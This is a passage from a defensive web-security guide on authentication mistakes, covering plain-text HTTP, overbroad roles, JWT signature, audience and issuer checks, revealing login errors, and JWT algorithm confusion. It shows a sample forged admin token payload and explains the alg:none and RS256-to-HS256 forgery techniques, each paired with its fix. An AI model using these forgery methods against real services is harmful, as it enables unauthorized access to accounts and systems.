13.3 No HTTPS¶
Without HTTPS (TLS encryption), every request travels in plain text. Anyone on the same network — a coffee shop's Wi-Fi, a compromised router, a malicious ISP — can read the full request, including:

Passwords submitted in login forms
JWT tokens in the Authorization header
Session cookies
All request and response bodies
HTTPS is not optional for any application that handles authentication. Modern browsers warn users about non-HTTPS sites, and services like Let's Encrypt provide free TLS certificates.

13.4 Overly Broad Roles¶
The principle of least privilege says that every user should have the minimum permissions needed to do their job. A system with only two roles — "user" and "admin" where admin can do everything — is fragile:

A customer support agent who only needs to view accounts gets full admin access.
A content moderator who only needs to flag posts can also delete users.
One compromised admin account gives the attacker total control.
Design roles that match actual job functions. It's better to have five specific roles than one overpowered "admin" role.

13.5 Not Validating JWT Signatures¶
A JWT is only trustworthy if you verify its signature. If your server accepts a token without checking the signature, an attacker can forge tokens with any claims they want:

{
"sub": "attacker",
"role": "admin",
"exp": 9999999999
}
Always use a well-maintained JWT library, and verify signatures against a key you trust — not just any key the token's header tells you to use.

13.6 Leaking Information in Error Messages¶
When a login fails, the error message matters. Compare these two responses:

Bad: "No account found with that email address." / "Incorrect password."
Good: "Invalid email or password."
The first approach tells an attacker which half of the credential pair they got right. If they know the email exists, they can focus on password guessing. The second approach reveals nothing about which part was wrong.

13.7 Skipping Audience or Issuer Validation¶
A signed token is valid. That doesn't mean it was meant for you. The confused-deputy attack from §4.5 lives here: an attacker holds a token issued by your IdP for some other API and replays it against yours. The signature checks out. The expiry is fine. If your verifier doesn't pin the expected aud and iss, that token sails through.

Every JWT verification call must:

Pin a specific aud value — the one that identifies this API.
Pin a specific iss value — the URL of the IdP you trust, exactly as it appears in tokens (no trailing slash mismatches).
Most JWT libraries take these as required parameters. Use them. Don't fall back on "well, the signature was valid."

13.8 Algorithm Confusion¶
Two related attacks exploit verifiers that don't pin the signing algorithm:

alg: none — A JWT header declaring "alg": "none" says "this token has no signature." A poorly-implemented verifier accepts the token as valid without any signature check at all. The attacker can forge any claims they like.

RS256 → HS256 key confusion — A more subtle variant. An RS256 token is signed with a private key and verified with a public key (which is, by design, public). An attacker takes the IdP's public key and uses it as if it were an HMAC secret to sign a forged HS256 token. If the verifier accepts whatever algorithm the token's header advertises, it will use the public key as the HMAC secret, recompute the same HMAC the attacker did, and conclude the signature is valid.

Both attacks have the same fix: pin the algorithm at verification time. Tell your library algorithms: ['RS256'] (or whatever you actually use) and never let the token's own header dictate the algorithm. Trusting the alg claim in an unvalidated header is letting the attacker pick the lock for you.
